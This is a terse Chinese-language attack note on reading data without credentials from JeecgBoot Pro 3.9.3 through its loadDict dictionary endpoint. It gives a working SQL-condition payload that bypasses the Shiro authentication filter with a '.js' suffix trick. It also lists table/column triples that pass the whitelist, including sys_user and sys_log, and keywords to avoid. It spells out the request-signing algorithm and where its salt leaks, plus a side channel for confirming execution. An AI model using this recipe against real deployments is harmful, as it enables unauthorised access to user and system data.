JeecgBoot Pro 3.9.3 /jeecgboot/sys/dict/loadDict/{dictCode}.js 零凭据读取补充要点（在既有 loadDict 弹药之上）：

1) dictCode 不是任意"表,text,value,条件"，而是**精确三元组白名单**（table,text_col,value_col 三者都校验），不在白名单回 `{"code":500,"message":"操作失败：白名单校验未通过！"}`。
2) 第 4 段（条件）是拼进 WHERE 的原生 SQL，可藏 .js：`1=1&&(@a.js:=1)&&@a.js`；MySQL 用户变量名里带 .js 即满足 Shiro 静态后缀 anon。
3) 另有**关键字黑名单**：select / exists / count(*) / user() / like / locate / 0x 等出现在 dictCode 里会回「参数存在SQL注入风险」。
4) 每条查询固定带 `LIMIT ?`，实测最多回 **10 行**（更多数据需靠条件 (id>'x') 分页）。
5) 实测白名单三元组样例：
   - (sys_fill_rule, rule_class, rule_code)  -> 列出规则类+规则编码
   - (sys_fill_rule, rule_code, id)         -> 列出规则编码+主键 id（可据此分页）
   - (sys_user, username, id)、(sys_depart, depart_name, id) 等常规表按同构三元组试
   - (sys_log, log_content, id)             -> 零凭据读系统异常日志（每次 10 行，可按 create_time 过滤，用于侧信道观察其它接口是否抛异常）
6) X-Sign 逐字算法（handler 参数为标准 dictCode 原串，不含 1=1 部分）：sign = MD5(JSON({"x-path-variable":<decodeURIComponent(pathvar)>},separators=(',',':'))+salt).upper()，headers X-Version:v3 / X-TIMESTAMP:ms / X-Sign；salt 在匿名可读的 /js/signMd5Utils-*.js。
7) 关联叶：零凭据 PUT /jeecgboot/sys/fillRule/executeRuleByCode/{ruleCode}.js 接受任意 JSON body 作 handler 入参，Druid sql.json 可实测 `SELECT ... FROM sys_fill_rule WHERE (rule_code = ?)` 计数随调用递增（+1/次）——用它给「未知回显的写/执行型接口」做执行旁证。